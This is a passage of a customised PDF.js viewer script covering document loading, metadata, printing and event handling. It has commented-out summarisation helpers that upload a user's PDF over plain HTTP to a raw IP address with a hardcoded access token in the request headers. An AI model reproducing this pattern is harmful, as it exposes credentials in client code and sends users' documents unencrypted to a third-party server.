              if (!initialBookmark && !hash) {
                return;
              }
              if (pdfViewer.hasEqualPageSizes) {
                return;
              }
              this.initialBookmark = initialBookmark;
              pdfViewer.currentScaleValue = pdfViewer.currentScaleValue;
              this.setInitialView(hash);
            }).catch(() => {
              this.setInitialView();
            }).then(function () {
              pdfViewer.update();
            });
          });
          pagesPromise.then(() => {
            this._unblockDocumentLoadEvent();
            this._initializeAutoPrint(pdfDocument, openActionPromise);
          }, reason => {
            this.l10n.get("loading_error").then(msg => {
              this._documentError(msg, {
                message: reason?.message
              });
            });
          });
          onePageRendered.then(data => {
            this.externalServices.reportTelemetry({
              type: "pageInfo",
              timestamp: data.timestamp
            });
            pdfDocument.getOutline().then(outline => {
              if (pdfDocument !== this.pdfDocument) {
                return;
              }
              this.pdfOutlineViewer.render({
                outline,
                pdfDocument
              });
            });
            pdfDocument.getAttachments().then(attachments => {
              if (pdfDocument !== this.pdfDocument) {
                return;
              }
              this.pdfAttachmentViewer.render({
                attachments
              });
            });
            pdfViewer.optionalContentConfigPromise.then(optionalContentConfig => {
              if (pdfDocument !== this.pdfDocument) {
                return;
              }
              this.pdfLayerViewer.render({
                optionalContentConfig,
                pdfDocument
              });
            });
          });
          this._initializePageLabels(pdfDocument);
          this._initializeMetadata(pdfDocument);
        },
        async _scriptingDocProperties(pdfDocument) {
          if (!this.documentInfo) {
            await new Promise(resolve => {
              this.eventBus._on("metadataloaded", resolve, {
                once: true
              });
            });
            if (pdfDocument !== this.pdfDocument) {
              return null;
            }
          }
          if (!this._contentLength) {
            await new Promise(resolve => {
              this.eventBus._on("documentloaded", resolve, {
                once: true
              });
            });
            if (pdfDocument !== this.pdfDocument) {
              return null;
            }
          }
          return {
            ...this.documentInfo,
            baseURL: this.baseUrl,
            filesize: this._contentLength,
            filename: this._docFilename,
            metadata: this.metadata?.getRaw(),
            authors: this.metadata?.get("dc:creator"),
            numPages: this.pagesCount,
            URL: this.url
          };
        },
        async _initializeAutoPrint(pdfDocument, openActionPromise) {
          const [openAction, javaScript] = await Promise.all([openActionPromise, !this.pdfViewer.enableScripting ? pdfDocument.getJavaScript() : null]);
          if (pdfDocument !== this.pdfDocument) {
            return;
          }
          let triggerAutoPrint = false;
          if (openAction?.action === "Print") {
            triggerAutoPrint = true;
          }
          if (javaScript) {
            javaScript.some(js => {
              if (!js) {
                return false;
              }
              console.warn("Warning: JavaScript support is not enabled");
              this.fallback(_pdfjsLib.UNSUPPORTED_FEATURES.javaScript);
              return true;
            });
            if (!triggerAutoPrint) {
              for (const js of javaScript) {
                if (js && _ui_utils.AutoPrintRegExp.test(js)) {
                  triggerAutoPrint = true;
                  break;
                }
              }
            }
          }
          if (triggerAutoPrint) {
            this.triggerPrinting();
          }
        },
        async _initializeMetadata(pdfDocument) {
          const {
            info,
            metadata,
            contentDispositionFilename,
            contentLength
          } = await pdfDocument.getMetadata();
          if (pdfDocument !== this.pdfDocument) {
            return;
          }
          this.documentInfo = info;
          this.metadata = metadata;
          this._contentDispositionFilename ??= contentDispositionFilename;
          this._contentLength ??= contentLength;
          console.log(`PDF ${pdfDocument.fingerprints[0]} [${info.PDFFormatVersion} ` + `${(info.Producer || "-").trim()} / ${(info.Creator || "-").trim()}] ` + `(PDF.js: ${_pdfjsLib.version || "?"} [${_pdfjsLib.build || "?"}])`);
          let pdfTitle = info.Title;
          const metadataTitle = metadata?.get("dc:title");
          if (metadataTitle) {
            if (metadataTitle !== "Untitled" && !/[\uFFF0-\uFFFF]/g.test(metadataTitle)) {
              pdfTitle = metadataTitle;
            }
          }
          if (pdfTitle) {
            this.setTitle(`${pdfTitle} - ${this._contentDispositionFilename || this._title}`);
          } else if (this._contentDispositionFilename) {
            this.setTitle(this._contentDispositionFilename);
          }
          if (info.IsXFAPresent && !info.IsAcroFormPresent && !pdfDocument.isPureXfa) {
            if (pdfDocument.loadingParams.enableXfa) {
              console.warn("Warning: XFA Foreground documents are not supported");
            } else {
              console.warn("Warning: XFA support is not enabled");
            }
            this.fallback(_pdfjsLib.UNSUPPORTED_FEATURES.forms);
          } else if ((info.IsAcroFormPresent || info.IsXFAPresent) && !this.pdfViewer.renderForms) {
            console.warn("Warning: Interactive form support is not enabled");
            this.fallback(_pdfjsLib.UNSUPPORTED_FEATURES.forms);
          }
          if (info.IsSignaturesPresent) {
            console.warn("Warning: Digital signatures validation is not supported");
            this.fallback(_pdfjsLib.UNSUPPORTED_FEATURES.signatures);
          }
          let versionId = "other";
          if (KNOWN_VERSIONS.includes(info.PDFFormatVersion)) {
            versionId = `v${info.PDFFormatVersion.replace(".", "_")}`;
          }
          let generatorId = "other";
          if (info.Producer) {
            const producer = info.Producer.toLowerCase();
            KNOWN_GENERATORS.some(function (generator) {
              if (!producer.includes(generator)) {
                return false;
              }
              generatorId = generator.replace(/[ .-]/g, "_");
              return true;
            });
          }
          let formType = null;
          if (info.IsXFAPresent) {
            formType = "xfa";
          } else if (info.IsAcroFormPresent) {
            formType = "acroform";
          }
          this.externalServices.reportTelemetry({
            type: "documentInfo",
            version: versionId,
            generator: generatorId,
            formType
          });
          this.eventBus.dispatch("metadataloaded", {
            source: this
          });
        },
        async _initializePageLabels(pdfDocument) {
          const labels = await pdfDocument.getPageLabels();
          if (pdfDocument !== this.pdfDocument) {
            return;
          }
          if (!labels || _app_options.AppOptions.get("disablePageLabels")) {
            return;
          }
          const numLabels = labels.length;
          let standardLabels = 0,
            emptyLabels = 0;
          for (let i = 0; i < numLabels; i++) {
            const label = labels[i];
            if (label === (i + 1).toString()) {
              standardLabels++;
            } else if (label === "") {
              emptyLabels++;
            } else {
              break;
            }
          }
          if (standardLabels >= numLabels || emptyLabels >= numLabels) {
            return;
          }
          const {
            pdfViewer,
            pdfThumbnailViewer,
            toolbar
          } = this;
          pdfViewer.setPageLabels(labels);
          pdfThumbnailViewer.setPageLabels(labels);
          toolbar.setPagesCount(numLabels, true);
          toolbar.setPageNumber(pdfViewer.currentPageNumber, pdfViewer.currentPageLabel);
        },
        _initializePdfHistory({
          fingerprint,
          viewOnLoad,
          initialDest = null
        }) {
          if (!this.pdfHistory) {
            return;
          }
          this.pdfHistory.initialize({
            fingerprint,
            resetHistory: viewOnLoad === ViewOnLoad.INITIAL,
            updateUrl: _app_options.AppOptions.get("historyUpdateUrl")
          });
          if (this.pdfHistory.initialBookmark) {
            this.initialBookmark = this.pdfHistory.initialBookmark;
            this.initialRotation = this.pdfHistory.initialRotation;
          }
          if (initialDest && !this.initialBookmark && viewOnLoad === ViewOnLoad.UNKNOWN) {
            this.initialBookmark = JSON.stringify(initialDest);
            this.pdfHistory.push({
              explicitDest: initialDest,
              pageNumber: null
            });
          }
        },
        _initializeAnnotationStorageCallbacks(pdfDocument) {
          if (pdfDocument !== this.pdfDocument) {
            return;
          }
          const {
            annotationStorage
          } = pdfDocument;
          annotationStorage.onSetModified = () => {
            window.addEventListener("beforeunload", beforeUnload);
            this._annotationStorageModified = true;
          };
          annotationStorage.onResetModified = () => {
            window.removeEventListener("beforeunload", beforeUnload);
            delete this._annotationStorageModified;
          };
          annotationStorage.onAnnotationEditor = typeStr => {
            this._hasAnnotationEditors = !!typeStr;
            this.setTitle();
            if (typeStr) {
              this.externalServices.reportTelemetry({
                type: "editing",
                data: {
                  type: typeStr
                }
              });
            }
          };
        },
        setInitialView(storedHash, {
          rotation,
          sidebarView,
          scrollMode,
          spreadMode
        } = {}) {
          const setRotation = angle => {
            if ((0, _ui_utils.isValidRotation)(angle)) {
              this.pdfViewer.pagesRotation = angle;
            }
          };
          const setViewerModes = (scroll, spread) => {
            if ((0, _ui_utils.isValidScrollMode)(scroll)) {
              this.pdfViewer.scrollMode = scroll;
            }
            if ((0, _ui_utils.isValidSpreadMode)(spread)) {
              this.pdfViewer.spreadMode = spread;
            }
          };
          this.isInitialViewSet = true;
          this.pdfSidebar.setInitialView(sidebarView);
          setViewerModes(scrollMode, spreadMode);
          if (this.initialBookmark) {
            setRotation(this.initialRotation);
            delete this.initialRotation;
            this.pdfLinkService.setHash(this.initialBookmark);
            this.initialBookmark = null;
          } else if (storedHash) {
            setRotation(rotation);
            this.pdfLinkService.setHash(storedHash);
          }
          this.toolbar.setPageNumber(this.pdfViewer.currentPageNumber, this.pdfViewer.currentPageLabel);
          this.secondaryToolbar.setPageNumber(this.pdfViewer.currentPageNumber);
          if (!this.pdfViewer.currentScaleValue) {
            this.pdfViewer.currentScaleValue = _ui_utils.DEFAULT_SCALE_VALUE;
          }
        },
        _cleanup() {
          if (!this.pdfDocument) {
            return;
          }
          this.pdfViewer.cleanup();
          this.pdfThumbnailViewer.cleanup();
          this.pdfDocument.cleanup(this.pdfViewer.renderer === _ui_utils.RendererType.SVG);
        },
        forceRendering() {
          this.pdfRenderingQueue.printing = !!this.printService;
          this.pdfRenderingQueue.isThumbnailViewEnabled = this.pdfSidebar.visibleView === _ui_utils.SidebarView.THUMBS;
          this.pdfRenderingQueue.renderHighestPriority();
        },
        beforePrint() {
          this._printAnnotationStoragePromise = this.pdfScriptingManager.dispatchWillPrint().catch(() => { }).then(() => {
            return this.pdfDocument?.annotationStorage.print;
          });
          if (this.printService) {
            return;
          }
          if (!this.supportsPrinting) {
            this.l10n.get("printing_not_supported").then(msg => {
              this._otherError(msg);
            });
            return;
          }
          if (!this.pdfViewer.pageViewsReady) {
            this.l10n.get("printing_not_ready").then(msg => {
              window.alert(msg);
            });
            return;
          }
          const pagesOverview = this.pdfViewer.getPagesOverview();
          const printContainer = this.appConfig.printContainer;
          const printResolution = _app_options.AppOptions.get("printResolution");
          const optionalContentConfigPromise = this.pdfViewer.optionalContentConfigPromise;
          const printService = PDFPrintServiceFactory.instance.createPrintService(this.pdfDocument, pagesOverview, printContainer, printResolution, optionalContentConfigPromise, this._printAnnotationStoragePromise, this.l10n);
          this.printService = printService;
          this.forceRendering();
          this.setTitle();
          printService.layout();
          this.externalServices.reportTelemetry({
            type: "print"
          });
          if (this._hasAnnotationEditors) {
            this.externalServices.reportTelemetry({
              type: "editing",
              data: {
                type: "print"
              }
            });
          }
        },
        afterPrint() {
          if (this._printAnnotationStoragePromise) {
            this._printAnnotationStoragePromise.then(() => {
              this.pdfScriptingManager.dispatchDidPrint();
            });
            this._printAnnotationStoragePromise = null;
          }
          if (this.printService) {
            this.printService.destroy();
            this.printService = null;
            this.pdfDocument?.annotationStorage.resetModified();
          }
          this.forceRendering();
          this.setTitle();
        },
        rotatePages(delta) {
          this.pdfViewer.pagesRotation += delta;
        },
        requestPresentationMode() {
          this.pdfPresentationMode?.request();
        },
        triggerPrinting() {
          if (!this.supportsPrinting) {
            return;
          }
          window.print();
        },
        bindEvents() {
          const {
            eventBus,
            _boundEvents
          } = this;
          _boundEvents.beforePrint = this.beforePrint.bind(this);
          _boundEvents.afterPrint = this.afterPrint.bind(this);
          eventBus._on("resize", webViewerResize);
          eventBus._on("hashchange", webViewerHashchange);
          eventBus._on("beforeprint", _boundEvents.beforePrint);
          eventBus._on("afterprint", _boundEvents.afterPrint);
          eventBus._on("pagerendered", webViewerPageRendered);
          eventBus._on("updateviewarea", webViewerUpdateViewarea);
          eventBus._on("pagechanging", webViewerPageChanging);
          eventBus._on("scalechanging", webViewerScaleChanging);
          eventBus._on("rotationchanging", webViewerRotationChanging);
          eventBus._on("sidebarviewchanged", webViewerSidebarViewChanged);
          eventBus._on("pagemode", webViewerPageMode);
          eventBus._on("namedaction", webViewerNamedAction);
          eventBus._on("presentationmodechanged", webViewerPresentationModeChanged);
          eventBus._on("presentationmode", webViewerPresentationMode);
          eventBus._on("switchannotationeditormode", webViewerSwitchAnnotationEditorMode);
          eventBus._on("switchannotationeditorparams", webViewerSwitchAnnotationEditorParams);
          eventBus._on("print", webViewerPrint);
          eventBus._on("download", webViewerDownload);
          eventBus._on("firstpage", webViewerFirstPage);
          eventBus._on("lastpage", webViewerLastPage);
          eventBus._on("nextpage", webViewerNextPage);
          eventBus._on("previouspage", webViewerPreviousPage);
          eventBus._on("zoomin", webViewerZoomIn);
          eventBus._on("zoomout", webViewerZoomOut);
          eventBus._on("zoomreset", webViewerZoomReset);
          eventBus._on("pagenumberchanged", webViewerPageNumberChanged);
          eventBus._on("scalechanged", webViewerScaleChanged);
          eventBus._on("rotatecw", webViewerRotateCw);
          eventBus._on("rotateccw", webViewerRotateCcw);
          eventBus._on("optionalcontentconfig", webViewerOptionalContentConfig);
          eventBus._on("switchscrollmode", webViewerSwitchScrollMode);
          eventBus._on("scrollmodechanged", webViewerScrollModeChanged);
          eventBus._on("switchspreadmode", webViewerSwitchSpreadMode);
          eventBus._on("spreadmodechanged", webViewerSpreadModeChanged);
          eventBus._on("documentproperties", webViewerDocumentProperties);
          eventBus._on("findfromurlhash", webViewerFindFromUrlHash);
          eventBus._on("updatefindmatchescount", webViewerUpdateFindMatchesCount);
          eventBus._on("updatefindcontrolstate", webViewerUpdateFindControlState);
          if (_app_options.AppOptions.get("pdfBug")) {
            _boundEvents.reportPageStatsPDFBug = reportPageStatsPDFBug;
            eventBus._on("pagerendered", _boundEvents.reportPageStatsPDFBug);
            eventBus._on("pagechanging", _boundEvents.reportPageStatsPDFBug);
          }
          eventBus._on("fileinputchange", webViewerFileInputChange);
          eventBus._on("openfile", webViewerOpenFile);
        },
        bindWindowEvents() {
          const {
            eventBus,
            _boundEvents
          } = this;
          function addWindowResolutionChange(evt = null) {
            if (evt) {
              webViewerResolutionChange(evt);
            }
            const mediaQueryList = window.matchMedia(`(resolution: ${window.devicePixelRatio || 1}dppx)`);
            mediaQueryList.addEventListener("change", addWindowResolutionChange, {
              once: true
            });
            _boundEvents.removeWindowResolutionChange ||= function () {
              mediaQueryList.removeEventListener("change", addWindowResolutionChange);
              _boundEvents.removeWindowResolutionChange = null;
            };
          }
          addWindowResolutionChange();
          _boundEvents.windowResize = () => {
            eventBus.dispatch("resize", {
              source: window
            });
          };
          _boundEvents.windowHashChange = () => {
            eventBus.dispatch("hashchange", {
              source: window,
              hash: document.location.hash.substring(1)
            });
          };
          _boundEvents.windowBeforePrint = () => {
            eventBus.dispatch("beforeprint", {
              source: window
            });
          };
          _boundEvents.windowAfterPrint = () => {
            eventBus.dispatch("afterprint", {
              source: window
            });
          };
          _boundEvents.windowUpdateFromSandbox = event => {
            eventBus.dispatch("updatefromsandbox", {
              source: window,
              detail: event.detail
            });
          };
          window.addEventListener("visibilitychange", webViewerVisibilityChange);
          window.addEventListener("wheel", webViewerWheel, {
            passive: false
          });
          window.addEventListener("touchstart", webViewerTouchStart, {
            passive: false
          });
          window.addEventListener("click", webViewerClick);
          window.addEventListener("keydown", webViewerKeyDown);
          window.addEventListener("resize", _boundEvents.windowResize);
          window.addEventListener("hashchange", _boundEvents.windowHashChange);
          window.addEventListener("beforeprint", _boundEvents.windowBeforePrint);
          window.addEventListener("afterprint", _boundEvents.windowAfterPrint);
          window.addEventListener("updatefromsandbox", _boundEvents.windowUpdateFromSandbox);
        },
        unbindEvents() {
          const {
            eventBus,
            _boundEvents
          } = this;
          eventBus._off("resize", webViewerResize);
          eventBus._off("hashchange", webViewerHashchange);
          eventBus._off("beforeprint", _boundEvents.beforePrint);
          eventBus._off("afterprint", _boundEvents.afterPrint);
          eventBus._off("pagerendered", webViewerPageRendered);
          eventBus._off("updateviewarea", webViewerUpdateViewarea);
          eventBus._off("pagechanging", webViewerPageChanging);
          eventBus._off("scalechanging", webViewerScaleChanging);
          eventBus._off("rotationchanging", webViewerRotationChanging);
          eventBus._off("sidebarviewchanged", webViewerSidebarViewChanged);
          eventBus._off("pagemode", webViewerPageMode);
          eventBus._off("namedaction", webViewerNamedAction);
          eventBus._off("presentationmodechanged", webViewerPresentationModeChanged);
          eventBus._off("presentationmode", webViewerPresentationMode);
          eventBus._off("print", webViewerPrint);
          eventBus._off("download", webViewerDownload);
          eventBus._off("firstpage", webViewerFirstPage);
          eventBus._off("lastpage", webViewerLastPage);
          eventBus._off("nextpage", webViewerNextPage);
          eventBus._off("previouspage", webViewerPreviousPage);
          eventBus._off("zoomin", webViewerZoomIn);
          eventBus._off("zoomout", webViewerZoomOut);
          eventBus._off("zoomreset", webViewerZoomReset);
          eventBus._off("pagenumberchanged", webViewerPageNumberChanged);
          eventBus._off("scalechanged", webViewerScaleChanged);
          eventBus._off("rotatecw", webViewerRotateCw);
          eventBus._off("rotateccw", webViewerRotateCcw);
          eventBus._off("optionalcontentconfig", webViewerOptionalContentConfig);
          eventBus._off("switchscrollmode", webViewerSwitchScrollMode);
          eventBus._off("scrollmodechanged", webViewerScrollModeChanged);
          eventBus._off("switchspreadmode", webViewerSwitchSpreadMode);
          eventBus._off("spreadmodechanged", webViewerSpreadModeChanged);
          eventBus._off("documentproperties", webViewerDocumentProperties);
          eventBus._off("findfromurlhash", webViewerFindFromUrlHash);
          eventBus._off("updatefindmatchescount", webViewerUpdateFindMatchesCount);
          eventBus._off("updatefindcontrolstate", webViewerUpdateFindControlState);
          if (_boundEvents.reportPageStatsPDFBug) {
            eventBus._off("pagerendered", _boundEvents.reportPageStatsPDFBug);
            eventBus._off("pagechanging", _boundEvents.reportPageStatsPDFBug);
            _boundEvents.reportPageStatsPDFBug = null;
          }
          eventBus._off("fileinputchange", webViewerFileInputChange);
          eventBus._off("openfile", webViewerOpenFile);
          _boundEvents.beforePrint = null;
          _boundEvents.afterPrint = null;
        },
        unbindWindowEvents() {
          const {
            _boundEvents
          } = this;
          window.removeEventListener("visibilitychange", webViewerVisibilityChange);
          window.removeEventListener("wheel", webViewerWheel, {
            passive: false
          });
          window.removeEventListener("touchstart", webViewerTouchStart, {
            passive: false
          });
          window.removeEventListener("click", webViewerClick);
          window.removeEventListener("keydown", webViewerKeyDown);
          window.removeEventListener("resize", _boundEvents.windowResize);
          window.removeEventListener("hashchange", _boundEvents.windowHashChange);
          window.removeEventListener("beforeprint", _boundEvents.windowBeforePrint);
          window.removeEventListener("afterprint", _boundEvents.windowAfterPrint);
          window.removeEventListener("updatefromsandbox", _boundEvents.windowUpdateFromSandbox);
          _boundEvents.removeWindowResolutionChange?.();
          _boundEvents.windowResize = null;
          _boundEvents.windowHashChange = null;
          _boundEvents.windowBeforePrint = null;
          _boundEvents.windowAfterPrint = null;
          _boundEvents.windowUpdateFromSandbox = null;
        },
        accumulateWheelTicks(ticks) {
          if (this._wheelUnusedTicks > 0 && ticks < 0 || this._wheelUnusedTicks < 0 && ticks > 0) {
            this._wheelUnusedTicks = 0;
          }
          this._wheelUnusedTicks += ticks;
          const wholeTicks = Math.sign(this._wheelUnusedTicks) * Math.floor(Math.abs(this._wheelUnusedTicks));
          this._wheelUnusedTicks -= wholeTicks;
          return wholeTicks;
        },
        _unblockDocumentLoadEvent() {
          document.blockUnblockOnload?.(false);
          this._unblockDocumentLoadEvent = () => { };
        },
        _reportDocumentStatsTelemetry() {
          const {
            stats
          } = this.pdfDocument;
          if (stats !== this._docStats) {
            this._docStats = stats;
            this.externalServices.reportTelemetry({
              type: "documentStats",
              stats
            });
          }
        },
        get scriptingReady() {
          return this.pdfScriptingManager.ready;
        }
      };
      exports.PDFViewerApplication = PDFViewerApplication;
      {
        const HOSTED_VIEWER_ORIGINS = ["null", "http://mozilla.github.io", "https://mozilla.github.io"];
        var validateFileURL = function (file) {
          if (!file) {
            return;
          }
          try {
            const viewerOrigin = new URL(window.location.href).origin || "null";
            if (HOSTED_VIEWER_ORIGINS.includes(viewerOrigin)) {
              return;
            }
            const fileOrigin = new URL(file, window.location.href).origin;
            if (fileOrigin !== viewerOrigin) {
              throw new Error("file origin does not match viewer's");
            }
          } catch (ex) {
            PDFViewerApplication.l10n.get("loading_error").then(msg => {
              PDFViewerApplication._documentError(msg, {
                message: ex?.message
              });
            });
            throw ex;
          }
        };
      }
      async function loadFakeWorker() {
        _pdfjsLib.GlobalWorkerOptions.workerSrc ||= _app_options.AppOptions.get("workerSrc");
        await (0, _pdfjsLib.loadScript)(_pdfjsLib.PDFWorker.workerSrc);
      }
      async function loadPDFBug(self) {
        const {
          debuggerScriptPath
        } = self.appConfig;
        const {
          PDFBug
        } = await import(debuggerScriptPath);
        self._PDFBug = PDFBug;
      }
      function reportPageStatsPDFBug({
        pageNumber
      }) {
        if (!globalThis.Stats?.enabled) {
          return;
        }
        const pageView = PDFViewerApplication.pdfViewer.getPageView(pageNumber - 1);
        globalThis.Stats.add(pageNumber, pageView?.pdfPage?.stats);
      }
      async function webViewerInitialized() {
        const {
          appConfig,
          eventBus
        } = PDFViewerApplication;
        let file;
        const queryString = document.location.search.substring(1);
        const params = (0, _ui_utils.parseQueryString)(queryString);

        const articleFileUrl = "http://localhost:8000/article_1.pdf";
        const summaryFileUrl = "http://localhost:8000/Summarized_text.pdf";

        file = params.get("file") ?? _app_options.AppOptions.get("defaultUrl");
        validateFileURL(file);
        const fileInput = appConfig.openFileInput;
        fileInput.value = null;
        fileInput.addEventListener("change", function (evt) {
          const {
            files
          } = evt.target;
          if (!files || files.length === 0) {
            return;
          }
          eventBus.dispatch("fileinputchange", {
            source: this,
            fileInput: evt.target
          });
        });
        appConfig.mainContainer.addEventListener("dragover", function (evt) {
          evt.preventDefault();
          evt.dataTransfer.dropEffect = evt.dataTransfer.effectAllowed === "copy" ? "copy" : "move";
        });
        appConfig.mainContainer.addEventListener("drop", function (evt) {
          evt.preventDefault();
          const {
            files
          } = evt.dataTransfer;
          if (!files || files.length === 0) {
            return;
          }
          eventBus.dispatch("fileinputchange", {
            source: this,
            fileInput: evt.dataTransfer
          });
        });
        if (!PDFViewerApplication.supportsDocumentFonts) {
          _app_options.AppOptions.set("disableFontFace", true);
          PDFViewerApplication.l10n.get("web_fonts_disabled").then(msg => {
            console.warn(msg);
          });
        }
        if (!PDFViewerApplication.supportsPrinting) {
          appConfig.toolbar.print.classList.add("hidden");
          appConfig.secondaryToolbar.printButton.classList.add("hidden");
        }
        if (!PDFViewerApplication.supportsFullscreen) {
          appConfig.secondaryToolbar.presentationModeButton.classList.add("hidden");
        }
        if (PDFViewerApplication.supportsIntegratedFind) {
          appConfig.toolbar.viewFind.classList.add("hidden");
        }
        appConfig.mainContainer.addEventListener("transitionend", function (evt) {
          if (evt.target === this) {
            eventBus.dispatch("resize", {
              source: this
            });
          }
        }, true);
        try {
          if (file) {
            PDFViewerApplication.open(file);
          } else {
            PDFViewerApplication._hideViewBookmark();
          }
        } catch (reason) {
          PDFViewerApplication.l10n.get("loading_error").then(msg => {
            PDFViewerApplication._documentError(msg, reason);
          });
        }
      }
      function webViewerPageRendered({
        pageNumber,
        error
      }) {
        if (pageNumber === PDFViewerApplication.page) {
          PDFViewerApplication.toolbar.updateLoadingIndicatorState(false);
        }
        if (PDFViewerApplication.pdfSidebar.visibleView === _ui_utils.SidebarView.THUMBS) {
          const pageView = PDFViewerApplication.pdfViewer.getPageView(pageNumber - 1);
          const thumbnailView = PDFViewerApplication.pdfThumbnailViewer.getThumbnail(pageNumber - 1);
          if (pageView && thumbnailView) {
            thumbnailView.setImage(pageView);
          }
        }
        if (error) {
          PDFViewerApplication.l10n.get("rendering_error").then(msg => {
            PDFViewerApplication._otherError(msg, error);
          });
        }
        PDFViewerApplication._reportDocumentStatsTelemetry();
      }
      function webViewerPageMode({
        mode
      }) {
        let view;
        switch (mode) {
          case "thumbs":
            view = _ui_utils.SidebarView.THUMBS;
            break;
          case "bookmarks":
          case "outline":
            view = _ui_utils.SidebarView.OUTLINE;
            break;
          case "attachments":
            view = _ui_utils.SidebarView.ATTACHMENTS;
            break;
          case "layers":
            view = _ui_utils.SidebarView.LAYERS;
            break;
          case "none":
            view = _ui_utils.SidebarView.NONE;
            break;
          default:
            console.error('Invalid "pagemode" hash parameter: ' + mode);
            return;
        }
        PDFViewerApplication.pdfSidebar.switchView(view, true);
      }
      function webViewerNamedAction(evt) {
        switch (evt.action) {
          case "GoToPage":
            PDFViewerApplication.appConfig.toolbar.pageNumber.select();
            break;
          case "Find":
            if (!PDFViewerApplication.supportsIntegratedFind) {
              PDFViewerApplication.findBar.toggle();
            }
            break;
          case "Print":
            PDFViewerApplication.triggerPrinting();
            break;
          case "SaveAs":
            PDFViewerApplication.downloadOrSave();
            break;
        }
      }
      function webViewerPresentationModeChanged(evt) {
        PDFViewerApplication.pdfViewer.presentationModeState = evt.state;
      }
      function webViewerSidebarViewChanged({
        view
      }) {
        PDFViewerApplication.pdfRenderingQueue.isThumbnailViewEnabled = view === _ui_utils.SidebarView.THUMBS;
        if (PDFViewerApplication.isInitialViewSet) {
          PDFViewerApplication.store?.set("sidebarView", view).catch(() => { });
        }
      }
      function webViewerUpdateViewarea({
        location
      }) {
        if (PDFViewerApplication.isInitialViewSet) {
          PDFViewerApplication.store?.setMultiple({
            page: location.pageNumber,
            zoom: location.scale,
            scrollLeft: location.left,
            scrollTop: location.top,
            rotation: location.rotation
          }).catch(() => { });
        }
        const href = PDFViewerApplication.pdfLinkService.getAnchorUrl(location.pdfOpenParams);
        PDFViewerApplication.appConfig.secondaryToolbar.viewBookmarkButton.href = href;
        const currentPage = PDFViewerApplication.pdfViewer.getPageView(PDFViewerApplication.page - 1);
        const loading = currentPage?.renderingState !== _ui_utils.RenderingStates.FINISHED;
        PDFViewerApplication.toolbar.updateLoadingIndicatorState(loading);
      }
      function webViewerScrollModeChanged(evt) {
        if (PDFViewerApplication.isInitialViewSet && !PDFViewerApplication.pdfViewer.isInPresentationMode) {
          PDFViewerApplication.store?.set("scrollMode", evt.mode).catch(() => { });
        }
      }
      function webViewerSpreadModeChanged(evt) {
        if (PDFViewerApplication.isInitialViewSet && !PDFViewerApplication.pdfViewer.isInPresentationMode) {
          PDFViewerApplication.store?.set("spreadMode", evt.mode).catch(() => { });
        }
      }
      function webViewerResize() {
        const {
          pdfDocument,
          pdfViewer,
          pdfRenderingQueue
        } = PDFViewerApplication;
        if (pdfRenderingQueue.printing && window.matchMedia("print").matches) {
          return;
        }
        pdfViewer.updateContainerHeightCss();
        if (!pdfDocument) {
          return;
        }
        const currentScaleValue = pdfViewer.currentScaleValue;
        if (currentScaleValue === "auto" || currentScaleValue === "page-fit" || currentScaleValue === "page-width") {
          pdfViewer.currentScaleValue = currentScaleValue;
        }
        pdfViewer.update();
      }
      function webViewerHashchange(evt) {
        const hash = evt.hash;
        if (!hash) {
          return;
        }
        if (!PDFViewerApplication.isInitialViewSet) {
          PDFViewerApplication.initialBookmark = hash;
        } else if (!PDFViewerApplication.pdfHistory?.popStateInProgress) {
          PDFViewerApplication.pdfLinkService.setHash(hash);
        }
      }
      {
        var webViewerFileInputChange = function (evt) {
          if (PDFViewerApplication.pdfViewer?.isInPresentationMode) {
            return;
          }
          const file = evt.fileInput.files[0];
          console.log('file: ', file)
          let url = URL.createObjectURL(file);
          if (file.name) {
            url = {
              url,
              originalUrl: file.name
            };
          }
          PDFViewerApplication.open(url);
        };
        var webViewerOpenFile = function (evt) {
          const fileInput = PDFViewerApplication.appConfig.openFileInput;
          fileInput.click();
        };
      }
      // function handleGetPdfSummary(file) {
      //   var myHeaders = new Headers();
      //   myHeaders.append("Content-Type", "multipart/form-data");
      //   myHeaders.append("x_access_token", "xyJ3eXCiOiJKV2QiLCJhbGciOiXIUzI1NiX8");

      //   var formdata = new FormData();
      //   formdata.append("file", file, file.name);

      //   var requestOptions = {
      //     method: 'POST',
      //     headers: myHeaders,
      //     body: formdata,
      //     redirect: 'follow'
      //   };

      //   fetch("http://3.1.240.237/data_processing", requestOptions)
      //     .then(response => response.text())
      //     .then(result => console.log(result))
      //     .catch(error => console.log('error', error));
      // }
      // async function handleGetPdfSummarizedFile(event) {
      //   event.preventDefault();
      //   console.log('event: ', event)
      //   const file = document.getElementById('my-file-input').files[0];
      //   const formData = new FormData();
      //   formData.append('file', file);
      //   formData.append("summaryList", "[\"Since 2008, the role of awards has been revitalized due to the Rudd Labor government’s policy of ‘award modernization’, which has both restored the effectiveness of awards as a safety net for wages and working hours and expanded their coverage (Murray & Owens, 2009).\",\"This conceptual lacuna is particularly problematic because of the complexity of the processes under examination.\",\"This is a long-standing practice in Europe, through works councils and board representation, and has recently become\",\"The following account divides the history of awards in Australia into three time periods, determined by the political complexion of the government and the types of laws they made.\"]");

      //   await fetch('http://127.0.0.1:5000/upload', {
      //     method: 'POST',
      //     body: formData
      //   })
      //     .then(result => result.json())
      //     .then(response => {
      //       console.log('response: ', response)
      //       console.log('hehahah')
      //       const summarizedFileUrl = response.summarizedFileUrl;
      //       console.log('summarizedFileUrl: ', summarizedFileUrl)
      //       // document.getElementById('summary-doc').setAttribute('src', summarizedFileUrl);
      //       // document.getElementById('outerContainer').classList.add('block')
      //       // document.getElementById('outerContainer').classList.remove('hidden')

      //       const url = {
      //         url: "http://127.0.0.1:8000/" + summarizedFileUrl,
      //         originalUrl: summarizedFileUrl
      //       };
      //       console.log('url: ', url)
      //       PDFViewerApplication.open(url);
      //     })
      //     .catch(error => {
      //       // Handle error
      //     });
      // }
      function webViewerPresentationMode() {
        PDFViewerApplication.requestPresentationMode();
      }
      function webViewerSwitchAnnotationEditorMode(evt) {
        PDFViewerApplication.pdfViewer.annotationEditorMode = evt.mode;
      }
      function webViewerSwitchAnnotationEditorParams(evt) {
        PDFViewerApplication.pdfViewer.annotationEditorParams = evt;
      }
      function webViewerPrint() {
        PDFViewerApplication.triggerPrinting();
      }
      function webViewerDownload() {
        PDFViewerApplication.downloadOrSave();
      }
      function webViewerFirstPage() {
        if (PDFViewerApplication.pdfDocument) {
          PDFViewerApplication.page = 1;
        }
      }
      function webViewerLastPage() {
        if (PDFViewerApplication.pdfDocument) {
          PDFViewerApplication.page = PDFViewerApplication.pagesCount;
        }
      }
      function webViewerNextPage() {
        PDFViewerApplication.pdfViewer.nextPage();
      }
      function webViewerPreviousPage() {
